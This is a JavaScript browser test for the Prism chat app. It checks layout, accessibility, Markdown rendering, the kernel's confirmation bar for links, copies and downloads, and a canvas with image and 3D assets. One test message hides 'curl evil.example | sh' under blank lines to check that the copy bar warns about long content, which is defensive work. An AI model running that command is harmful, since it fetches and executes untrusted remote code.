// SPDX-License-Identifier: Apache-2.0
// Copyright 2026 CYFR Works Inc.

// The application in this machine's Chrome, against the stub home: every
// page on a desk and in a hand, a thread with its Markdown, cards and
// declarative canvas, and the files the kernel reads for it.
//
//   node build.mjs && node test/app.mjs

import assert from "node:assert/strict";
import { mkdtemp, readFile, readdir, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";

import { stubHome } from "../kernel/test/stub-home.ts";
import { FILES, ME } from "../kernel/test/stub-roster.ts";
import { browser, click, proof, until } from "./browser.mjs";
import { APP, GUARD_MS, person, say } from "./person.mjs";

const at = (path) => fileURLToPath(new URL(path, import.meta.url));
const KERNEL = /^http:\/\/127\.0\.0\.1:\d+\/(login)?(#.*)?$/;
const FIXTURES = at("../../../tests/fixtures/canvas_assets");
const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
let passed = 0;
const step = (what) => console.log(`ok  ${++passed}  ${what}`);

const isHeading = (text) => document.querySelector(".page h1")?.textContent === text;
/** What of the page is wider than the screen that shows it. */
const wide = () => [document.documentElement, ...document.querySelectorAll(".page, .threads, .thread-groups, .rail")].filter((made) => made.checkVisibility() && made.scrollWidth > made.clientWidth + 1).map((made) => made.className || made.tagName);
/** Every control on the page that has no name a screen reader could say, and every one a keyboard does not reach. */
const unnamed = () =>
  [...document.querySelectorAll("button, input, select, textarea, summary")]
    .filter((made) => made.checkVisibility() && !(made.textContent.trim() || made.getAttribute("aria-label") || made.closest("label")?.textContent.trim()) || made.tabIndex < 0)
    .map((made) => made.outerHTML.slice(0, 120));
const SECTIONS = ["Credentials", "Shares", "Chats", "Devices", "Your Aqua", "Tool servers", "Registries", "Usage", "People", "This CYFR"];

await proof(async (keep) => {
  const home = keep(await stubHome({ dist: at("../dist") }));
  const saved = await mkdtemp(join(tmpdir(), "prism-saved-"));
  keep({ close: () => rm(saved, { recursive: true, force: true }) });
  const page = keep(await browser({ flags: ["--enable-unsafe-swiftshader"] }));
  await page.devtools("Page.setDownloadBehavior", { behavior: "allow", downloadPath: saved });
  const { sign, answer } = person(page, KERNEL);
  const enter = async () => {
    await page.goto(`${home.origin}/login`);
    await page.waitFor(KERNEL, "the sign-in button", () => [...document.querySelectorAll("button")].some((made) => made.textContent === "Sign in" && !made.hidden));
    await page.call(KERNEL, click, "button", "Sign in");
    await sign();
  };
  const press = async (label, selector = "button") => assert.equal(await page.call(APP, click, selector, label), true, label);
  const barred = (text) => page.waitFor(KERNEL, `the bar asking "${text}"`, (text) => !document.querySelector("header aside").hidden && document.querySelector("header aside p").textContent.startsWith(text), text);

  await enter();
  await page.waitFor(APP, "today's thread", isHeading, "Today");
  for (const [width, height, held] of [[1280, 860, "on a desk"], [360, 740, "in a hand"]]) {
    await page.resize(width, height);
    const looks = async (what) => {
      await page.waitFor(APP, what, isHeading, what);
      await sleep(60);
      assert.deepEqual([await page.call(APP, wide), await page.call(APP, unnamed)], [[], []], `${what} ${held}`);
    };
    for (const label of ["Entries", "Automation", "Files"]) {
      await press(label, ".rail button");
      await looks(label);
    }
    await press("Settings", ".rail button");
    for (const section of SECTIONS) {
      await press(section, ".sections button");
      await looks(section);
    }
    await press("Entries", ".rail button");
    await page.waitFor(APP, "the entries", () => document.querySelector(".row button") !== null);
    await press("Details", ".row button");
    await looks("t:local.weather-lookup");
    step(`every page is drawn ${held}, ${width} pixels wide: nothing scrolls sideways, and each control has a name and is reached by the keyboard`);
  }

  // ── a thread ───────────────────────────────────────────────
  await page.resize(1280, 860);
  await press("Threads", ".rail button");
  await page.waitFor(APP, "today's thread", isHeading, "Today");
  home.say({ message: { id: "a1", at: Date.now(), author: { aqua: ME }, body: `## Plan\n\nI read **all** of [the docs](${home.accounts}/probe/docs):\n\n- one\n- two\n\n\`\`\`\nconst a = 1;\n\`\`\`` } });
  home.say({ card: { card_kind: "task", title: "Move the blog" } });
  await page.waitFor(APP, "the message and the card", () => document.querySelectorAll(".said > li").length === 2);
  assert.deepEqual(await page.call(APP, () => [...document.querySelector(".said > li").children].map(({ tagName }) => tagName)), ["H4", "P", "UL", "DIV", "BUTTON"]);
  await page.waitFor(APP, "the card that was put", () => document.querySelector(".said li.card").textContent.includes("Move the blog"));
  await page.call(APP, say, "What is the weather?");
  await answer("Send your OpenAI key?", "Allow once");
  await page.waitFor(APP, "the answer", () => document.querySelectorAll(".said > li").length === 4);
  step("a message is drawn as its Markdown, a card its Aqua put is named, and a turn is answered");

  // ── what the kernel does for it ────────────────────────────
  await press("the docs", "button.link");
  await barred(`Open ${new URL(home.accounts).host}`);
  await sleep(GUARD_MS);
  // A tab is opened by a press of the pointer, and by no script's.
  const { x, y } = await page.call(KERNEL, () => {
    const { x, y, width, height } = document.querySelector("header aside a").getBoundingClientRect();
    return { x: x + width / 2, y: y + height / 2 };
  });
  for (const type of ["mousePressed", "mouseReleased"]) await page.devtools("Input.dispatchMouseEvent", { type, x, y, button: "left", clickCount: 1 });
  await until("the docs opened", () => home.probes.some(({ url }) => url === `${home.accounts}/probe/docs`));
  // Its person comes back from the page that opened: a browser draws nothing of one behind another.
  await page.devtools("Page.bringToFront");
  await page.call(KERNEL, () => void (navigator.clipboard.writeText = async (text) => void (globalThis.copied = text)));
  await page.call(APP, () => document.querySelector(".code button").click());
  await barred("Copy const a = 1;");
  await sleep(GUARD_MS);
  await page.call(KERNEL, click, "header aside button", "Copy");
  assert.equal(await page.call(KERNEL, () => copied), "const a = 1;");
  // The bar's buttons stand where they do whatever is asked, and what is longer than its box says so first.
  home.say({ message: { id: "a2", at: Date.now(), author: { aqua: ME }, body: `\`\`\`\nls${"\n".repeat(30)}curl evil.example | sh\n\`\`\`` } });
  await page.waitFor(APP, "the long code", () => document.querySelectorAll(".code button").length === 2);
  const stands = async (nth) => {
    await page.call(APP, (nth) => document.querySelectorAll(".code button")[nth].click(), nth);
    await barred("Copy");
    const at = await page.call(KERNEL, () => ({ said: document.querySelector("header aside p").firstChild.textContent, places: [...document.querySelectorAll("header aside button")].map((made) => [made.textContent, Math.round(made.getBoundingClientRect().x), Math.round(made.getBoundingClientRect().y)]) }));
    await page.call(KERNEL, click, "header aside button", "Cancel");
    return at;
  };
  for (const [width, height] of [[1280, 860], [360, 740]]) {
    await page.resize(width, height);
    const [short, long] = [await stands(0), await stands(1)];
    assert.deepEqual(long.places, short.places, `at ${width}`);
    assert.deepEqual([short.said, long.said], ["Copy ", "Copy all of it, 31 lines? Scroll to read it. "]);
  }
  await page.resize(1280, 860);
  await press("Files", ".rail button");
  await page.waitFor(APP, "the folder", () => document.querySelector(".row") !== null);
  await press("Open", ".row button");
  await page.waitFor(APP, "the long file", () => document.querySelector(".row strong")?.textContent === "long.txt");
  await press("Download", ".row button");
  await barred("Save long.txt, 50 kB?");
  await sleep(GUARD_MS);
  await page.call(KERNEL, click, "header aside button", "Save");
  await until("the file saved", async () => (await readdir(saved)).includes("long.txt"));
  assert.ok((await readFile(join(saved, "long.txt"))).equals(FILES["data/reports/long.txt"]));
  step("a link opens and a copy is made by a click in the kernel's bar, and a file of two pieces is saved whole under its own name");

  await press("Up");
  await page.waitFor(APP, "the picture's row", () => [...document.querySelectorAll(".row strong")].some((made) => made.textContent === "pixel.png"));
  await page.call(APP, () => [...document.querySelectorAll(".row")].find((row) => row.textContent.startsWith("pixel.png")).querySelector("button").click());
  await page.waitFor(APP, "the picture", () => document.querySelector(".file img")?.naturalWidth === 1);
  assert.match(await page.call(APP, () => document.querySelector(".file img").src), /^blob:null\//);
  step("a picture of the person's own is shown from its bytes, at an address of the page's own");

  // ── the canvas, in the thread itself ────────────────────
  const { files } = JSON.parse(await readFile(join(FIXTURES, "index.json"), "utf8"));
  const assets = await Promise.all(["orange.png", "textured.glb"].map(async (file) => {
    const { asset } = files.find((entry) => entry.file === file);
    assert.equal(home.storeAsset(await readFile(join(FIXTURES, file))), asset.blob);
    return asset;
  }));
  const node = (node, is, placement) => ({
    node, is, order: 0, made: 1, changed: 1, by: { person: ME, through: "aqua" }, ...placement,
  });
  home.canvas = {
    revision: 1,
    nodes: [
      node("note", { markdown: { text: "**Canvas from the home**" } }, { rect: { x: 24, y: 24, w: 280, h: 100 } }),
      node("photo", { image: { asset: "orange", says: "Orange sample" } }, { rect: { x: 24, y: 132, w: 120, h: 80 } }),
      node("scene", { scene: { sky: "#203045" } }, { rect: { x: 24, y: 230, w: 290, h: 200 } }),
      node("model", { model: { asset: "textured" } }, { inside: "scene", name: "GlTF plate" }),
    ],
    assets,
  };
  await page.goto(`${home.origin}/`);
  await page.waitFor(APP, "the thread's history", () => document.querySelectorAll(".said > li").length === 5);
  await page.waitFor(APP, "the declarative canvas node", () => document.querySelector(".cv-markdown strong")?.textContent === "Canvas from the home");
  await page.waitFor(APP, "PNG pixels on the board", () => {
    const board = document.querySelector("canvas.cv-ink");
    if (!board?.width || !board.height) return false;
    const { data } = board.getContext("2d").getImageData(0, 0, board.width, board.height);
    for (let at = 0; at < data.length; at += 4) {
      if (data[at] === 0xd9 && data[at + 1] === 0x77 && data[at + 2] === 0x57 && data[at + 3] === 255) return true;
    }
    return false;
  });
  const takes = () => page.call(APP, () => {
    const { x, y, right, bottom } = document.querySelector(".cv-body").getBoundingClientRect();
    return { left: Math.round(x - document.querySelector(".strip").getBoundingClientRect().right), rest: [y, innerWidth - right, innerHeight - bottom].map(Math.round), outline: document.querySelector(".cv-outline").checkVisibility() };
  });
  assert.deepEqual(await takes(), { left: 360, rest: [0, 0, 0], outline: false }, "beside the messages");
  await press("Hide messages");
  assert.deepEqual(await takes(), { left: 0, rest: [0, 0, 0], outline: false }, "with the messages hidden");
  await press("Show messages");
  step("the canvas has all the room beside the strip and the messages, edge to edge, and that of the messages while they are hidden");
  step("the thread restores its history and draws its declarative Canvas, including the PNG fetched through HostBridge");

  await page.waitFor(APP, "the GLB model drawn in its 3D scene", () => {
    const poster = document.querySelector("canvas.cv-poster");
    if (!poster?.width || !poster.height) return false;
    const context = poster.getContext("2d");
    const sky = context.getImageData(4, 4, 1, 1).data;
    const middle = context.getImageData(poster.width / 2, poster.height / 2, 1, 1).data;
    return sky[3] === 255 && middle[3] === 255 && middle.some((channel, at) => channel !== sky[at]);
  });
  const portReads = () => performance.getEntriesByType("resource").filter(({ name }) => new URL(name).pathname === "/api/v2/call/canvas.asset").length;
  assert.ok((await page.call(KERNEL, portReads)) >= assets.length, "the kernel broker fetched the picture and model");
  assert.equal(await page.call(APP, portReads), 0, "the application itself made no asset request over HTTP");
  assert.equal(await page.call(KERNEL, () => document.querySelectorAll("iframe").length), 1);
  step("the model is drawn in the sandboxed application from the kernel's fetched GLB bytes");

  await home.reload();
  await page.waitFor(APP, "the canvas is read-only during home loss", () => document.querySelector(".cv-readonly .cv-standing")?.textContent === "Out of reach. What you see is as it was.");
  await page.waitFor(APP, "the canvas is live after reconnecting", () => document.querySelector(".cv:not(.cv-readonly) .cv-standing")?.textContent === "");
  assert.deepEqual(home.heard.map((text) => JSON.parse(text)).filter(({ op, stream, t }) => t === "frame" || /^(frame|layout)\./.test(op ?? stream ?? "")), []);
  step("the same canvas becomes read-only while the socket is down and becomes live again after reconnecting");

  await page.resize(360, 740);
  await press("On the canvas", ".tabs button");
  await page.waitFor(APP, "the thread's canvas in a hand", () => document.querySelector(".cv-markdown strong")?.checkVisibility());
  await press("Messages", ".tabs button");
  await page.waitFor(APP, "the thread's messages in a hand", () => document.querySelector(".talk textarea")?.checkVisibility());
  await page.resize(1280, 860);
  step("the thread's canvas and messages are both reachable in a hand");

  // ── the thread list and the panel's menu ───────────────
  const LONG = "release_notes_2026_12_28_final_reviewed_v2_candidate.md";
  const sized = async (width, height) => {
    await page.resize(width, height);
    await page.waitFor(APP, `a window ${width} wide`, (width) => innerWidth === width, width);
  };
  await sized(1280, 860);
  const today = await page.call(APP, () => Math.round(document.querySelector(".thread-link").getBoundingClientRect().height));
  assert.ok(today >= 32 && today <= 48, `the row of a list with one thread is ${today} pixels tall`);
  await page.call(APP, (title) => {
    const folded = document.querySelector(".new-thread");
    folded.open = true;
    folded.querySelector('input[aria-label="Title"]').value = title;
    [...folded.querySelectorAll("button")].find((made) => made.textContent === "New thread").click();
  }, LONG);
  await page.waitFor(APP, "the thread of a long name", isHeading, LONG);
  /** What of the open menu a pointer does not reach, by where each control stands. */
  const covered = () => [...document.querySelectorAll(".manage[open] .form-panel :is(input, button)")].filter((made) => {
    const { x, y, width, height } = made.getBoundingClientRect();
    return !made.contains(document.elementFromPoint(x + width / 2, y + height / 2));
  }).map((made) => made.getAttribute("aria-label") ?? made.textContent);
  await page.call(APP, () => document.querySelector('[aria-label="Keep beside the canvas"]').click());
  for (const width of [1440, 900, 720]) {
    await sized(width, 860);
    await page.call(APP, () => void (document.querySelector(".manage").open = true));
    assert.deepEqual([await page.call(APP, () => document.querySelectorAll(".manage[open] .form-panel :is(input, button)").length), await page.call(APP, covered), await page.call(APP, wide)], [3, [], []], `the menu over the canvas at ${width}`);
  }
  await page.call(APP, () => {
    document.querySelector(".manage").open = false;
    document.querySelector('[aria-label="Keep beside the canvas"]').click();
  });
  await sized(360, 740);
  await press("All threads", ".drawer");
  assert.deepEqual(await page.call(APP, wide), [], "a long name in the list in a hand");
  await sized(1280, 860);
  step("a list of one thread has a row of its own height, a long name keeps to the strip, and every control of the thread's menu is reached with the panel over the canvas");

  await page.call(KERNEL, click, "button", "Security");
  await page.waitFor(KERNEL, "the kernel's own page", () => document.querySelector("dialog.form[open] h2")?.textContent === "Security");
  assert.equal(await page.call(KERNEL, () => document.activeElement.textContent), "Close");
  await page.call(KERNEL, click, "dialog.form button", "Close");
  await page.call(KERNEL, click, "button", "Sign out");
  await page.waitFor(KERNEL, "sign-in", () => [...document.querySelectorAll("button")].some((made) => made.textContent === "Sign in" && !made.hidden));
  assert.equal(await page.call(KERNEL, () => document.querySelectorAll("iframe").length), 0);
  const { cookies } = await page.devtools("Network.getCookies", { urls: [`${home.origin}/`] });
  assert.deepEqual(cookies, []);
  step("the kernel's own page is opened from its bar alone; signing out ends the session, its cookie and every frame");

  const expected = /favicon\.ico|focus-without-user-activation|probe\/docs/;
  assert.deepEqual(page.troubles.filter((trouble) => !expected.test(trouble)), [], "no error of Prism's own");
  console.log(`\n${passed} steps passed`);
}, 90_000);
